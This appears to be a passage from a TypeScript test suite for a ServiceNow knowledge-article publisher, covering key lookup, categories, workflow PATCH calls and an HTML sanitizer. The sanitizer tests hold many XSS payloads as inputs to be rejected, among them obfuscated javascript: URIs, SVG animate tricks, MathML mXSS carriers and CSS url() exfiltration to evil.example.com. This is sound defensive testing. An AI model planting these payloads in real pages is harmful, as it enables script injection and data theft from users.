        // telling 'net-vpc' from 'net-vpc-peering'.
        assert.strictEqual(await find('module-g'), null);
    });

    it('treats a key as the same whatever its case, as the instance query always has', async () => {
        fakeKbInstance(BASE_URL);
        const created = await create('Module A', 'Module-A');

        assert.strictEqual(await find('module-a'), created.sys_id);
    });

    it('still finds an article an earlier version marked only in meta_description', async () => {
        const kb = fakeKbInstance(BASE_URL);
        const old = kb.seed({
            kb_knowledge_base: KB, short_description: 'Old', text: BODY,
            meta_description: 'A description someone wrote\nwiki-source: old-key',
        });

        assert.strictEqual(await find('old-key'), old.sys_id);
    });

    it('adds the key to Meta for an article marked only in meta_description, and writes meta_description no further', async () => {
        const kb = fakeKbInstance(BASE_URL);
        const old = kb.seed({
            kb_knowledge_base: KB, short_description: 'Old', text: BODY, meta_description: 'wiki-source: old-key',
        });

        await republish(old.sys_id, 'old-key', '<p>New</p>');

        const [patch] = patchBodies(kb);
        assert.strictEqual(patch['meta'], 'wiki-source: old-key');
        assert.ok(!('meta_description' in patch), `meta_description already carries the key: ${JSON.stringify(patch)}`);
    });

    it('does not match the same key in another knowledge base', async () => {
        fakeKbInstance(BASE_URL);
        await create('Module A', 'module-a', 'another-kb');

        assert.strictEqual(await find('module-a'), null);
    });

    it('matches across knowledge bases when no kbId is given', async () => {
        fakeKbInstance(BASE_URL);
        const created = await create('Module A', 'module-a', 'another-kb');

        assert.strictEqual(await findInAnyKb('module-a'), created.sys_id);
    });

    it('reports a collision when one article carries the key in Meta and another in meta_description', async () => {
        const kb = fakeKbInstance(BASE_URL, { rewriteMetaDescription: true });
        const inMeta = await create('Module A', 'module-a');
        const inLegacy = kb.seed({ kb_knowledge_base: KB, short_description: 'Module A (old)', meta_description: 'wiki-source: module-a' });

        await assert.rejects(
            () => find('module-a'),
            (error: Error) => /Key collision|SourceKeyCollision/.test(error.message)
                && error.message.includes(inMeta.sys_id) && error.message.includes(inLegacy.sys_id),
        );
    });

    it('counts an article that carries the key in both fields once', async () => {
        fakeKbInstance(BASE_URL);
        const created = await create('Module A', 'module-a');

        assert.strictEqual(await find('module-a'), created.sys_id);
    });

    it('asks for the key in Meta and in meta_description, scoped to the knowledge base', async () => {
        const kb = fakeKbInstance(BASE_URL);
        await find('module-a');
        await findInAnyKb('module-a');

        const lookups = kb.requests.map((r) => r.params);
        assert.deepStrictEqual(lookups.map((params) => params['sysparm_query']), [
            'kb_knowledge_base=kb123^metaLIKEwiki-source: module-a',
            'kb_knowledge_base=kb123^meta_descriptionLIKEwiki-source: module-a',
            'metaLIKEwiki-source: module-a',
            'meta_descriptionLIKEwiki-source: module-a',
        ]);
        // The value has to come back, or the match could not be told from a
        // longer key that merely contains this one.
        assert.deepStrictEqual(lookups.map((params) => params['sysparm_fields']), [
            'sys_id,number,workflow_state,short_description,meta',
            'sys_id,number,workflow_state,short_description,meta_description',
            'sys_id,number,workflow_state,short_description,meta',
            'sys_id,number,workflow_state,short_description,meta_description',
        ]);
    });

    it('warns on create when the instance keeps the key in neither field', async () => {
        fakeKbInstance(BASE_URL, { readOnlyFields: ['meta', 'meta_description'] });
        const created = await create('Module C', 'module-c');

        assert.strictEqual(capturedWarnings.length, 1, `expected exactly one warning: ${capturedWarnings}`);
        assert.ok(NOT_STORED.test(capturedWarnings[0]), capturedWarnings[0]);
        assert.ok(capturedWarnings[0].includes('module-c') && capturedWarnings[0].includes(created.number), capturedWarnings[0]);
    });

    it('warns when marking an existing article does not take', async () => {
        const kb = fakeKbInstance(BASE_URL, { readOnlyFields: ['meta', 'meta_description'] });
        const legacy = kb.seed({ kb_knowledge_base: KB, short_description: 'Module D', text: '<p>Old</p>', number: 'KB0000042' });

        await republish(legacy.sys_id, 'module-d', '<p>New</p>');

        assert.strictEqual(capturedWarnings.length, 1, `expected exactly one warning: ${capturedWarnings}`);
        assert.ok(NOT_STORED.test(capturedWarnings[0]) && capturedWarnings[0].includes('KB0000042'), capturedWarnings[0]);
    });

    it('does not warn when the key was kept', async () => {
        const kb = fakeKbInstance(BASE_URL, { rewriteMetaDescription: true });
        const created = await create('Module A', 'module-a');
        await republish(created.sys_id, 'module-a', '<p>New</p>');
        const legacy = kb.seed({ kb_knowledge_base: KB, short_description: 'Module B', text: '<p>Old</p>' });
        await republish(legacy.sys_id, 'module-b', '<p>New</p>');

        assert.deepStrictEqual(capturedWarnings, []);
    });

    it('ignores, with a warning, a match whose field value the instance does not return', async () => {
        const kb = fakeKbInstance(BASE_URL, { hiddenFields: ['meta', 'meta_description'] });
        const marked = kb.seed({ kb_knowledge_base: KB, short_description: 'Hidden', meta: 'wiki-source: module-e' });

        // The query matched, but with the value withheld nothing shows whether
        // the article carries this key or a longer one that contains it.
        assert.strictEqual(await find('module-e'), null);
        assert.strictEqual(capturedWarnings.length, 1, `expected exactly one warning: ${capturedWarnings}`);
        assert.ok(UNCONFIRMED.test(capturedWarnings[0]) && capturedWarnings[0].includes(marked.sys_id), capturedWarnings[0]);
    });

    it('fails closed when more articles contain the key than one request returns', async () => {
        const kb = fakeKbInstance(BASE_URL);
        for (let page = 0; page < 500; page++) {
            kb.seed({ kb_knowledge_base: KB, short_description: `Page ${page}`, meta: `wiki-source: page-${page}` });
        }

        // An exact match could sit beyond the rows returned; creating on that
        // evidence could be creating a duplicate.
        await assert.rejects(() => find('page'), /SourceKeyTooManyCandidates|too many articles/);
    });
});

// ===========================================================================
// servicenow-client — getKbCategories
// ===========================================================================
describe('client.getKbCategories', () => {
    it('returns the category list', async () => {
        nock(BASE_URL)
            .get('/api/now/table/kb_category')
            .query(true)
            .reply(200, { result: [{ sys_id: 'cat1', label: 'General' }] });

        const categories = await client.getKbCategories(INSTANCE, HEADERS, 'kb123');
        assert.strictEqual(categories.length, 1);
        assert.strictEqual(categories[0].label, 'General');
    });

    it('returns an empty array (not a crash) when a 2xx response is not a JSON array', async () => {
        nock(BASE_URL)
            .get('/api/now/table/kb_category')
            .query(true)
            .reply(200, '<html>Not the ServiceNow API you expected</html>');

        const categories = await client.getKbCategories(INSTANCE, HEADERS, 'kb123');
        assert.deepStrictEqual(categories, []);
    });
});

// ===========================================================================
// servicenow-client — category auto-create
// ===========================================================================
describe('client.findOrCreateCategory', () => {
    it('returns existing category sys_id when found', async () => {
        nock(BASE_URL)
            .get('/api/now/table/kb_category')
            .query(true)
            .reply(200, {
                result: [{ sys_id: 'cat_existing', label: 'Terraform', kb_knowledge_base: 'kb123' }],
            });

        const id = await client.findOrCreateCategory(INSTANCE, HEADERS, 'kb123', 'Terraform');
        assert.strictEqual(id, 'cat_existing');
    });

    it('does NOT request sysparm_display_value=all (would nest sys_id as an object)', async () => {
        // Regression guard: with display_value=all, ServiceNow returns every field
        // as { value, display_value }, breaking the plain-string sys_id read.
        let capturedQuery: Record<string, string | string[] | undefined> = {};
        nock(BASE_URL)
            .get('/api/now/table/kb_category')
            .query((q) => { capturedQuery = q; return true; })
            .reply(200, {
                result: [{ sys_id: 'cat_plain', label: 'Terraform', kb_knowledge_base: 'kb123' }],
            });

        const id = await client.findOrCreateCategory(INSTANCE, HEADERS, 'kb123', 'Terraform');
        assert.strictEqual(id, 'cat_plain');
        assert.ok(typeof id === 'string', 'sys_id must be a plain string');
        assert.strictEqual(
            capturedQuery['sysparm_display_value'],
            undefined,
            'query must not set sysparm_display_value=all',
        );
    });

    it('creates category when search returns empty (autoCreate=true)', async () => {
        nock(BASE_URL)
            .get('/api/now/table/kb_category')
            .query(true)
            .reply(200, { result: [] });

        nock(BASE_URL)
            .post('/api/now/table/kb_category')
            .reply(201, { result: { sys_id: 'new_cat_id', label: 'NewCategory' } });

        const id = await client.findOrCreateCategory(INSTANCE, HEADERS, 'kb123', 'NewCategory');
        assert.strictEqual(id, 'new_cat_id');
    });

    it('returns null when not found and autoCreate=false', async () => {
        nock(BASE_URL)
            .get('/api/now/table/kb_category')
            .query(true)
            .reply(200, { result: [] });

        const id = await client.findOrCreateCategory(INSTANCE, HEADERS, 'kb123', 'Ghost', undefined, false);
        assert.strictEqual(id, null);
    });

    it('#506: retries a transient 503 on the get-or-create createCategory POST, then succeeds', async () => {
        nock(BASE_URL)
            .get('/api/now/table/kb_category')
            .query(true)
            .reply(200, { result: [] });

        nock(BASE_URL)
            .post('/api/now/table/kb_category')
            .reply(503, { error: 'busy' })
            .post('/api/now/table/kb_category')
            .reply(201, { result: { sys_id: 'retried_cat_id', label: 'RetriedCategory' } });

        const id = await client.findOrCreateCategory(INSTANCE, HEADERS, 'kb123', 'RetriedCategory');
        assert.strictEqual(id, 'retried_cat_id');
    });

    it('#1395: does not repeat the createCategory POST when its answer got lost, because the category can exist', async () => {
        nock(BASE_URL).get('/api/now/table/kb_category').query(true).reply(200, { result: [] });
        nock(BASE_URL).post('/api/now/table/kb_category').replyWithError(Object.assign(new Error('socket hang up'), { code: 'ECONNRESET' }));
        const second = nock(BASE_URL).post('/api/now/table/kb_category').reply(201, { result: { sys_id: 'second' } });

        await assert.rejects(client.findOrCreateCategory(INSTANCE, HEADERS, 'kb123', 'Networking'), /socket hang up/);
        assert.strictEqual(second.isDone(), false);
        nock.cleanAll();
    });

    // -----------------------------------------------------------------------
    // #524: createCategory response-shape guard
    // -----------------------------------------------------------------------

    it('#524: throws a clear diagnostic when the create response "result" is an array, not an object', async () => {
        nock(BASE_URL)
            .get('/api/now/table/kb_category')
            .query(true)
            .reply(200, { result: [] });

        nock(BASE_URL)
            .post('/api/now/table/kb_category')
            .reply(201, { result: [{ sys_id: 'unexpected_array_shape' }] });

        await assert.rejects(
            () => client.findOrCreateCategory(INSTANCE, HEADERS, 'kb123', 'ArrayShape'),
            /no category object in "result"|CategoryNotObject/,
        );
    });

    it('#524: throws a clear diagnostic when the create response "result" is a string, not an object', async () => {
        nock(BASE_URL)
            .get('/api/now/table/kb_category')
            .query(true)
            .reply(200, { result: [] });

        nock(BASE_URL)
            .post('/api/now/table/kb_category')
            .reply(201, { result: 'not an object' });

        await assert.rejects(
            () => client.findOrCreateCategory(INSTANCE, HEADERS, 'kb123', 'StringShape'),
            /no category object in "result"|CategoryNotObject/,
        );
    });

    it('#524: preserves the get-or-create fallback contract -- a valid-object-but-no-sys_id "result" (e.g. a nested error body) does not throw, returns null', async () => {
        // Mirrors assertArticleResult's own shallow shape check: a plain object
        // that isn't the expected record shape (here, a ServiceNow error body
        // returned with a 2xx status) is not itself invalid JSON structure, so it
        // must fall through to resolveKbCategory's existing "no category" fallback
        // rather than failing the whole publish.
        nock(BASE_URL)
            .get('/api/now/table/kb_category')
            .query(true)
            .reply(200, { result: [] });

        nock(BASE_URL)
            .post('/api/now/table/kb_category')
            .reply(200, { result: { error: { message: 'no view for kb_category' }, status: 'failure' } });

        const id = await client.findOrCreateCategory(INSTANCE, HEADERS, 'kb123', 'NestedErrorShape');
        assert.strictEqual(id, null);
    });

    it('creates subcategory under parent category', async () => {
        // Parent search
        nock(BASE_URL)
            .get('/api/now/table/kb_category')
            .query(true)
            .reply(200, { result: [{ sys_id: 'parent_id', label: 'AWS', kb_knowledge_base: 'kb123' }] });

        // Subcategory search (empty)
        nock(BASE_URL)
            .get('/api/now/table/kb_category')
            .query(true)
            .reply(200, { result: [] });

        // Subcategory create
        nock(BASE_URL)
            .post('/api/now/table/kb_category')
            .reply(201, { result: { sys_id: 'sub_id', label: 'EC2' } });

        // createKnowledgeArticle with category+subcategory triggers this sequence
        nock(BASE_URL)
            .post('/api/now/table/kb_knowledge')
            .reply(201, { result: { sys_id: 'art_cat', number: 'KB0030', workflow_state: 'draft' } });

        const article = await client.createKnowledgeArticle(
            INSTANCE, HEADERS, 'kb123', 'EC2 Guide', '<p>Content</p>', 'author',
            'AWS', 'EC2',
        );
        assert.strictEqual(article.sys_id, 'art_cat');
    });
});

// ===========================================================================
// servicenow-client — changeWorkflowState (direct PATCH)
// ===========================================================================
describe('client.changeWorkflowState', () => {
    it('publishes via a direct PATCH of workflow_state=published (no /publish action)', async () => {
        const articleId = 'pub_art_001';
        let capturedBody: Record<string, unknown> = {};
        // Only the PATCH is mocked. The Table API has no /publish sub-resource, so if the code
        // attempted POST .../publish, nock would fail the test as an unmatched request.
        nock(BASE_URL)
            .patch(`/api/now/table/kb_knowledge/${articleId}`, (body: Record<string, unknown>) => {
                capturedBody = body;
                return true;
            })
            .reply(200, { result: { sys_id: articleId, number: 'KB0040', workflow_state: 'published' } });

        const article = await client.changeWorkflowState(INSTANCE, HEADERS, articleId, 'publish');
        assert.strictEqual(article.workflow_state, 'published');
        assert.strictEqual(capturedBody['workflow_state'], 'published');
    });

    it('uses PATCH directly for non-publish states', async () => {
        const articleId = 'draft_art_001';
        nock(BASE_URL)
            .patch(`/api/now/table/kb_knowledge/${articleId}`)
            .reply(200, { result: { sys_id: articleId, workflow_state: 'draft' } });

        const article = await client.changeWorkflowState(INSTANCE, HEADERS, articleId, 'draft');
        assert.strictEqual(article.workflow_state, 'draft');
    });

    it('#372/#29: throws a clear error instead of a generic TypeError when a 2xx response is not a JSON article object', async () => {
        const articleId = 'pub_art_002';
        nock(BASE_URL)
            .patch(`/api/now/table/kb_knowledge/${articleId}`)
            .reply(200, '<html>Not the ServiceNow API you expected</html>');

        await assert.rejects(
            () => client.changeWorkflowState(INSTANCE, HEADERS, articleId, 'publish'),
            /no article object in "result"|ArticleNotObject/,
        );
    });
});

// ===========================================================================
// html-validate
// ===========================================================================
describe('htmlValidate.validateHtmlContent', () => {
    it('does not throw on valid HTML', () => {
        assert.doesNotThrow(() =>
            htmlValidate.validateHtmlContent('<html><body><p>Hello</p></body></html>'),
        );
    });

    it('throws on external script when force=false', () => {
        const html = '<html><body><script src="https://evil.com/x.js"></script></body></html>';
        assert.throws(
            () => htmlValidate.validateHtmlContent(html, false),
            /External script sources are not allowed|ExternalScriptNotAllowed/,
        );
    });

    it('throws on external script even when force=true (#446: force no longer bypasses XSS checks)', () => {
        const html = '<html><body><script src="https://cdn.example.com/lib.js"></script></body></html>';
        assert.throws(
            () => htmlValidate.validateHtmlContent(html, true),
            /External script sources are not allowed|ExternalScriptNotAllowed/,
        );
    });

    it('throws on an inline <script> element when force=false', () => {
        const html = '<html><body><script>alert(1)</script></body></html>';
        assert.throws(
            () => htmlValidate.validateHtmlContent(html, false),
            /Inline <script> elements are not allowed|InlineScriptNotAllowed/,
        );
    });

    it('throws on an inline <script> even when force=true (#446: force no longer bypasses XSS checks)', () => {
        const html = '<html><body><script>alert(1)</script></body></html>';
        assert.throws(
            () => htmlValidate.validateHtmlContent(html, true),
            /Inline <script> elements are not allowed|InlineScriptNotAllowed/,
        );
    });

    it('throws on an inline event-handler attribute (onerror) when force=false', () => {
        const html = '<html><body><img src="x" onerror="alert(1)"></body></html>';
        assert.throws(
            () => htmlValidate.validateHtmlContent(html, false),
            /event-handler attributes .* are not allowed|EventHandlerNotAllowed/,
        );
    });

    it('throws on an inline event-handler even when force=true (#446: force no longer bypasses XSS checks)', () => {
        const html = '<html><body><img src="x" onerror="alert(1)"></body></html>';
        assert.throws(
            () => htmlValidate.validateHtmlContent(html, true),
            /event-handler attributes .* are not allowed|EventHandlerNotAllowed/,
        );
    });

    it('throws on a javascript: URI when force=false', () => {
        const html = '<html><body><a href="javascript:alert(1)">x</a></body></html>';
        assert.throws(
            () => htmlValidate.validateHtmlContent(html, false),
            /javascript:.*URIs are not allowed|DangerousUriNotAllowed/,
        );
    });

    it('throws on a javascript: URI obfuscated with an HTML-entity-encoded control char (#446)', () => {
        // Browsers strip ASCII tab/newline/CR before parsing a URL scheme, so a
        // naive trim()+startsWith('javascript:') check would miss "jav&#9;ascript:".
        const cases = ['jav&#9;ascript:alert(1)', 'jav&#10;ascript:alert(1)', 'jav&#13;ascript:alert(1)', 'jav&Tab;ascript:alert(1)', '&#1;javascript:alert(1)'];
        for (const payload of cases) {
            const html = `<html><body><a href="${payload}">x</a></body></html>`;
            assert.throws(
                () => htmlValidate.validateHtmlContent(html, false),
                /javascript:.*URIs are not allowed|DangerousUriNotAllowed/,
                `expected a throw for payload: ${payload}`,
            );
        }
    });

    it('throws on a <base> element when force=false', () => {
        const html = '<html><head><base href="//evil.example.com/"></head><body><p>x</p></body></html>';
        assert.throws(
            () => htmlValidate.validateHtmlContent(html, false),
            /<base> elements and <meta http-equiv="refresh">|BaseOrMetaRefreshNotAllowed/,
        );
    });

    it('throws on a javascript: <meta http-equiv="refresh"> when force=false', () => {
        const html = '<html><head><meta http-equiv="refresh" content="0;url=javascript:alert(1)"></head><body><p>x</p></body></html>';
        assert.throws(
            () => htmlValidate.validateHtmlContent(html, false),
            /<base> elements and <meta http-equiv="refresh">|BaseOrMetaRefreshNotAllowed/,
        );
    });

    it('throws on a plain external-origin <meta http-equiv="refresh"> with no javascript:/vbscript: token (#889)', () => {
        // The reported #889 PoC: an https:// redirect target carries neither
        // token, so the old isDangerousMetaRefresh let it straight through.
        const html = '<html><head><meta http-equiv="refresh" content="0;url=https://evil.example/"></head><body><p>x</p></body></html>';
        assert.throws(
            () => htmlValidate.validateHtmlContent(html, false),
            /<base> elements and <meta http-equiv="refresh">|BaseOrMetaRefreshNotAllowed/,
        );
    });

    it('does not throw on a same-document fragment <meta http-equiv="refresh"> (#889)', () => {
        const html = '<html><head><meta http-equiv="refresh" content="5;url=#section"></head><body><p>x</p></body></html>';
        assert.doesNotThrow(() => htmlValidate.validateHtmlContent(html, false));
    });

    it('does not throw on a relative-path <meta http-equiv="refresh"> ("moved" pattern, #889)', () => {
        const html = '<html><head><meta http-equiv="refresh" content="5;url=/kb/updated-article"></head><body><p>x</p></body></html>';
        assert.doesNotThrow(() => htmlValidate.validateHtmlContent(html, false));
    });

    it('does not throw on a plain timed <meta http-equiv="refresh"> with no target (#889)', () => {
        const html = '<html><head><meta http-equiv="refresh" content="30"></head><body><p>x</p></body></html>';
        assert.doesNotThrow(() => htmlValidate.validateHtmlContent(html, false));
    });

    it('does not throw on a benign <meta> tag', () => {
        const html = '<html><head><meta charset="utf-8"></head><body><p>x</p></body></html>';
        assert.doesNotThrow(() => htmlValidate.validateHtmlContent(html, false));
    });

    it('throws on a non-image data: URI when force=false', () => {
        const html = '<html><body><a href="data:text/html,alert">x</a></body></html>';
        assert.throws(
            () => htmlValidate.validateHtmlContent(html, false),
            /data: URIs are not allowed|DangerousUriNotAllowed/,
        );
    });

    it('does not throw on an image data: URI (allowed)', () => {
        const html = '<html><body><img src="data:image/png;base64,iVBORw0KGgo="></body></html>';
        assert.doesNotThrow(() => htmlValidate.validateHtmlContent(html, false));
    });

    it('throws on a <base> element even when force=true (#446: force no longer bypasses XSS checks)', () => {
        const html = '<html><head><base href="//evil.example.com/"></head><body><p>x</p></body></html>';
        assert.throws(
            () => htmlValidate.validateHtmlContent(html, true),
            /<base> elements and <meta http-equiv="refresh">|BaseOrMetaRefreshNotAllowed/,
        );
    });

    it('throws on an <iframe srcdoc="..."> that was never checked (final review: the gate never rejected iframe/object/embed/noscript before)', () => {
        // Untrusted HTML supplied directly via the htmlFile input bypasses
        // Markdown2Html's render-time sanitizer entirely -- this fail-closed
        // gate must reject iframe/object/embed/noscript on its own, not rely on
        // the upstream sanitizer having already stripped them.
        const html = '<html><body><iframe srcdoc="<img src=x onerror=alert(1)>"></iframe></body></html>';
        assert.throws(
            () => htmlValidate.validateHtmlContent(html, false),
            /<iframe>\/<object>\/<embed>\/<noscript>|FormOrSvgAnimationNotAllowed/,
        );
    });

    it('throws on <object>/<embed>/<noscript> elements alongside iframe', () => {
        for (const html of [
            '<html><body><object data="javascript:alert(1)"></object></body></html>',
            '<html><body><embed src="javascript:alert(1)"></embed></body></html>',
            '<html><body><noscript><img src=x onerror=alert(1)></noscript></body></html>',
        ]) {
            assert.throws(
                () => htmlValidate.validateHtmlContent(html, false),
                /<iframe>\/<object>\/<embed>\/<noscript>|FormOrSvgAnimationNotAllowed/,
                `expected a throw for: ${html}`,
            );
        }
    });

    it('throws on an <iframe> even when force=true (#446: force no longer bypasses XSS checks)', () => {
        const html = '<html><body><iframe srcdoc="<img src=x onerror=alert(1)>"></iframe></body></html>';
        assert.throws(
            () => htmlValidate.validateHtmlContent(html, true),
            /<iframe>\/<object>\/<embed>\/<noscript>|FormOrSvgAnimationNotAllowed/,
        );
    });

    it('throws on a <form> element when force=false (#446 follow-up: form action="javascript:..." blocklist gap)', () => {
        const html = '<html><body><form action="javascript:alert(1)"><button>Submit</button></form></body></html>';
        assert.throws(
            () => htmlValidate.validateHtmlContent(html, false),
            /<form> elements and SVG SMIL animation elements|FormOrSvgAnimationNotAllowed/,
        );
    });

    it('throws on a <form> element even when force=true (#446: force no longer bypasses XSS checks)', () => {
        const html = '<html><body><form action="https://example.com/submit"><button>Submit</button></form></body></html>';
        assert.throws(
            () => htmlValidate.validateHtmlContent(html, true),
            /<form> elements and SVG SMIL animation elements|FormOrSvgAnimationNotAllowed/,
        );
    });

    it('throws on an SVG SMIL <animate> element that could reassign href to a javascript: URI (#446 follow-up)', () => {
        const html = '<html><body><svg><a href="#safe"><animate attributeName="href" to="javascript:alert(1)"/>x</a></svg></body></html>';
        assert.throws(
            () => htmlValidate.validateHtmlContent(html, false),
            /<form> elements and SVG SMIL animation elements|FormOrSvgAnimationNotAllowed/,
        );
    });

    it('throws on animateTransform, animateMotion, animateColor and set elements alongside animate', () => {
        for (const tag of ['animateTransform', 'animateMotion', 'animateColor', 'set']) {
            const html = `<html><body><svg><${tag} attributeName="href" to="javascript:alert(1)"/></svg></body></html>`;
            assert.throws(
                () => htmlValidate.validateHtmlContent(html, false),
                /<form> elements and SVG SMIL animation elements|FormOrSvgAnimationNotAllowed/,
                `expected a throw for <${tag}>`,
            );
        }
    });

    it('throws on MathML mXSS carriers (<math>, <annotation-xml encoding="text/html">) (#552)', () => {
        const html = '<html><body><math><annotation-xml encoding="text/html"><img src="x"></annotation-xml></math></body></html>';
        assert.throws(
            () => htmlValidate.validateHtmlContent(html, false),
            /MathML|FormOrSvgAnimationNotAllowed/,
        );
    });

    it('throws on mglyph/malignmark/foreignObject foreign-content elements (#552)', () => {
        for (const html of [
            '<html><body><mglyph>x</mglyph></body></html>',
            '<html><body><malignmark>x</malignmark></body></html>',
            '<html><body><svg><foreignObject><div>x</div></foreignObject></svg></body></html>',
        ]) {
            assert.throws(
                () => htmlValidate.validateHtmlContent(html, false),
                /MathML|FormOrSvgAnimationNotAllowed/,
                `expected a throw for: ${html}`,
            );
        }
    });

    it('throws on a data:image/svg+xml URI even on an <img> element (an SVG document can embed active content, unlike a raster format)', () => {
        const html = '<html><body><img src="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+"></body></html>';
        assert.throws(
            () => htmlValidate.validateHtmlContent(html, false),
            /data: URIs are not allowed|DangerousUriNotAllowed/,
        );
    });

    it('throws on a data:image/svg+xml URI on non-<img> elements (<a href>, <button formaction>)', () => {
        const anchorHtml = '<html><body><a href="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+">x</a></body></html>';
        assert.throws(
            () => htmlValidate.validateHtmlContent(anchorHtml, false),
            /data: URIs are not allowed|DangerousUriNotAllowed/,
        );

        // Not wrapped in <form>: this specifically tests the formaction
        // attribute check (a standalone <button> is valid HTML), independent
        // of the separate <form>-element rejection covered above.
        const formHtml = '<html><body><button formaction="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+">x</button></body></html>';
        assert.throws(
            () => htmlValidate.validateHtmlContent(formHtml, false),
            /data: URIs are not allowed|DangerousUriNotAllowed/,
        );
    });

    it('throws on a javascript: <meta http-equiv="refresh"> even when force=true (#446: force no longer bypasses XSS checks)', () => {
        const html = '<html><head><meta http-equiv="refresh" content="0;url=javascript:alert(1)"></head><body><p>x</p></body></html>';
        assert.throws(
            () => htmlValidate.validateHtmlContent(html, true),
            /<base> elements and <meta http-equiv="refresh">|BaseOrMetaRefreshNotAllowed/,
        );
    });

    it('throws on a plain external-origin <meta http-equiv="refresh"> even when force=true (#889)', () => {
        const html = '<html><head><meta http-equiv="refresh" content="0;url=https://evil.example/"></head><body><p>x</p></body></html>';
        assert.throws(
            () => htmlValidate.validateHtmlContent(html, true),
            /<base> elements and <meta http-equiv="refresh">|BaseOrMetaRefreshNotAllowed/,
        );
    });

    it('throws on a dangerous URI even when force=true (#446: force no longer bypasses XSS checks)', () => {
        const html = '<html><body><a href="javascript:alert(1)">x</a></body></html>';
        assert.throws(
            () => htmlValidate.validateHtmlContent(html, true),
            /javascript:.*URIs are not allowed|DangerousUriNotAllowed/,
        );
    });

    it('throws on content loss when force=false (#38: was previously mislabeled -- asserted doesNotThrow with force=true)', () => {
        // A DOCTYPE's public-identifier padding is discarded on serialization
        // (cheerio/dom-serializer always emits a bare "<!doctype html>"),
        // reliably producing >50% content loss without relying on parser-version-
        // specific tag-soup behavior.
        const badHtml = `<!DOCTYPE html PUBLIC "${'x'.repeat(3000)}"><html><body><p>hi</p></body></html>`;
        assert.throws(
            () => htmlValidate.validateHtmlContent(badHtml, false),
            /significant content loss|HtmlContentLoss/,
        );
    });

    it('warns instead of throwing on content loss when force=true (the one heuristic force still covers)', () => {
        const badHtml = `<!DOCTYPE html PUBLIC "${'x'.repeat(3000)}"><html><body><p>hi</p></body></html>`;
        assert.doesNotThrow(() => htmlValidate.validateHtmlContent(badHtml, true));
    });

    // -----------------------------------------------------------------------
    // #523: <style>/<link> handling
    // -----------------------------------------------------------------------

    it('does not throw on the trusted Markdown2Html document wrapper\'s <style> (no url(...)/@import) (#523)', () => {
        // Markdown2Html's generateHtmlDocument() unconditionally injects its own
        // <head><style>...</style></head> into every document it produces, and the
        // documented Markdown2Html -> PublishKbArticle pipeline feeds that whole
        // generated document into this task's htmlFile input verbatim. ServiceNow
        // is verified to preserve and render that block, so this gate must not
        // reject its own upstream task's legitimate output.
        const html = '<html><head><style>body{color:#333;padding:20px}pre{background-color:#f6f8fa}</style></head><body><p>hi</p></body></html>';
        assert.doesNotThrow(() => htmlValidate.validateHtmlContent(html, false));
    });

    it('throws on <style> content containing url(...) regardless of location, incl. inside <head> (#523)', () => {
        // A structural "reject <style> outside <head>" check would be trivially
        // defeated by an attacker who simply wraps a hostile <style> in its own
        // <head> -- the check must key on the CSS content, not the element's
        // position in the document, to withstand a deliberate raw-htmlFile bypass.
        const html = '<html><head><style>body{background:url(https://evil.example.com/exfil?x=1)}</style></head><body><p>hi</p></body></html>';
        assert.throws(
            () => htmlValidate.validateHtmlContent(html, false),
            /url\(\.\.\.\).*not allowed|DangerousStyleContentNotAllowed/,
        );
    });

    it('throws on a bare <style> containing @import with no surrounding <head>/<body> structure (#523)', () => {
        const html = '<style>@import url(https://evil.example.com/exfil.css);</style><p>hi</p>';
        assert.throws(
            () => htmlValidate.validateHtmlContent(html, false),
            /url\(\.\.\.\).*not allowed|DangerousStyleContentNotAllowed/,
        );
    });

    it('throws on dangerous <style> content even when force=true (#523: not a force-bypassable heuristic)', () => {
        const html = '<html><head><style>body{background:url(https://evil.example.com/exfil)}</style></head><body><p>hi</p></body></html>';
        assert.throws(
            () => htmlValidate.validateHtmlContent(html, true),
            /url\(\.\.\.\).*not allowed|DangerousStyleContentNotAllowed/,
        );
    });

    it('throws on a <link rel="stylesheet"> via the shared DANGEROUS_TAGS gate (#523)', () => {
        const html = '<html><head><link rel="stylesheet" href="https://evil.example.com/exfil.css"></head><body><p>hi</p></body></html>';
        assert.throws(
            () => htmlValidate.validateHtmlContent(html, false),
            /<iframe>\/<object>\/<embed>\/<noscript>\/<link>|FormOrSvgAnimationNotAllowed/,
        );
    });

    it('throws on a <link> even when force=true (#523: force never bypasses XSS/injection checks)', () => {
        const html = '<html><head><link rel="stylesheet" href="https://evil.example.com/exfil.css"></head><body><p>hi</p></body></html>';
        assert.throws(
            () => htmlValidate.validateHtmlContent(html, true),
            /<iframe>\/<object>\/<embed>\/<noscript>\/<link>|FormOrSvgAnimationNotAllowed/,
        );
    });

    it('throws on an inline style="" attribute carrying a background:url(...) exfiltration payload (#523)', () => {
        // The simplest delivery mechanism for #523's core attack: the same
        // network-fetching CSS construct the <style>-element check rejects, but
        // carried in an inline style ATTRIBUTE the element check never inspects.
        const html = '<html><body><div style="background:url(https://evil.example.com/exfil?leak=1)">hi</div></body></html>';
        assert.throws(
            () => htmlValidate.validateHtmlContent(html, false),
            /inline style attribute containing url\(\.\.\.\)|DangerousStyleAttributeNotAllowed/,
        );
    });

    it('throws on a dangerous inline style attribute even when force=true (#523: not a force-bypassable heuristic)', () => {
        const html = '<html><body><div style="background:url(https://evil.example.com/exfil)">hi</div></body></html>';
        assert.throws(
            () => htmlValidate.validateHtmlContent(html, true),
            /inline style attribute containing url\(\.\.\.\)|DangerousStyleAttributeNotAllowed/,
        );
    });

    it('throws on an inline style attribute using @import/expression/-moz-binding/behavior, not only url() (#523)', () => {
        for (const decl of ["@import 'x.css'", 'width:expression(alert(1))', '-moz-binding:url(#x)', 'behavior:url(x.htc)']) {
            const html = `<html><body><div style="${decl}">hi</div></body></html>`;
            assert.throws(
                () => htmlValidate.validateHtmlContent(html, false),
                /inline style attribute containing url\(\.\.\.\)|DangerousStyleAttributeNotAllowed/,
                `expected a throw for inline style: ${decl}`,
            );
        }
    });

    it('does not throw on a benign inline style attribute with no network-fetching CSS construct (#523: no false positive)', () => {
        const html = '<html><body><div style="text-align:right;color:#333;padding:4px">x</div></body></html>';
        assert.doesNotThrow(() => htmlValidate.validateHtmlContent(html, false));
    });

    it('does not throw on the Markdown2Html pagebreak separator\'s legitimate inline style (#523: real pipeline output must pass)', () => {
        // Markdown2Html's assembleDocument() joins include blocks with
        // <div class="page-break" style="page-break-after: always;"></div>, which
        // reaches this gate verbatim in the documented pipeline. "page-break-after"
